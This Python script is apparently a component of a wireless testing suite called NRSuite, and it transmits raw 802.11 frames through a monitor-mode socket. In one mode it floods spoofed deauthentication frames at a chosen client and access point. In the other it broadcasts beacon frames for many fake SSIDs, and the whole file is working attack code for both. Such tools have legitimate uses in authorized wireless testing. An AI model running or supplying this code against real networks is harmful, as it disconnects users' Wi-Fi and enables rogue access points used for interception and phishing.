"""Native monitor-frame transmitter, invoked only by an explicit NRSuite tool action."""
import base64
import json
import os
import signal
import socket
import struct
import sys
import time

RADIOTAP = b"\0\0\x08\0\0\0\0\0"
running = True


def mac(value):
    raw = bytes.fromhex(value.replace(":", ""))
    if len(raw) != 6:
        raise ValueError("Invalid MAC address")
    return raw


def deauth(bssid, client, reason, sequence):
    ap = mac(bssid)
    return RADIOTAP + b"\xc0\0\0\0" + mac(client) + ap + ap + struct.pack("<HH", (sequence & 4095) << 4, reason)


def beacon(ssid, bssid, channel, sequence, hidden=False):
    name = ssid.encode("utf-8")
    if len(name) > 32 or not 1 <= channel <= 196:
        raise ValueError("Invalid beacon configuration")
    if hidden:
        name = b""
    ap = mac(bssid)
    header = b"\x80\0\0\0" + b"\xff" * 6 + ap + ap + struct.pack("<H", (sequence & 4095) << 4)
    fixed = struct.pack("<QHH", int(time.monotonic() * 1_000_000), 100, 1)
    rates = b"\x82\x84\x8b\x96" if channel <= 14 else b"\x8c\x98\xb0"
    return RADIOTAP + header + fixed + bytes([0, len(name)]) + name + bytes([1, len(rates)]) + rates + bytes([3, 1, channel])


def main():
    global running
    config = json.loads(base64.b64decode(sys.argv[1], validate=True))
    iface = sys.argv[2]
    mode = config["mode"]
    if mode not in ("deauth", "beacon"):
        raise ValueError("Unknown native transmitter")
    signal.signal(signal.SIGTERM, lambda *_: globals().__setitem__("running", False))
    signal.signal(signal.SIGINT, lambda *_: globals().__setitem__("running", False))
    sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
    sock.bind((iface, 0))
    sent = failed = sequence = 0
    started = last = time.monotonic()
    interval = max(.001, config["interval_ms"] / 1000)
    addresses = []
    if mode == "beacon":
        for index, name in enumerate(config["ssids"]):
            raw = bytearray(os.urandom(6) if config["random_bssid"] else bytes([2, 78, 82, 83, 85, index]))
            raw[0] = (raw[0] & 254) | 2
            addresses.append(":".join(f"{x:02x}" for x in raw))

    def report(final=False, error=None):
        print(json.dumps({"sent": sent, "failed": failed, "elapsed_ms": int((time.monotonic() - started) * 1000), "final": final, "error": error}), flush=True)

    try:
        while running:
            if mode == "deauth" and config["count"] > 0 and sent + failed >= config["count"]:
                break
            frames = [deauth(config["bssid"], config["client"], config["reason"], sequence)] if mode == "deauth" else [
                beacon(name, addresses[i], config["channel"], sequence + i, config["hidden"]) for i, name in enumerate(config["ssids"])
            ]
            for frame in frames:
                if not running:
                    break
                try:
                    if sock.send(frame) != len(frame):
                        raise OSError("Partial monitor-frame write")
                    sent += 1
                except OSError as exc:
                    failed += 1
                    report(True, str(exc))
                    return 1
                sequence += 1
            now = time.monotonic()
            if now - last >= .5:
                report()
                last = now
            time.sleep(interval)
        report(True)
        return 0
    finally:
        sock.close()


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except Exception as exc:
        print(json.dumps({"error": str(exc), "final": True}), flush=True)
        raise SystemExit(1)
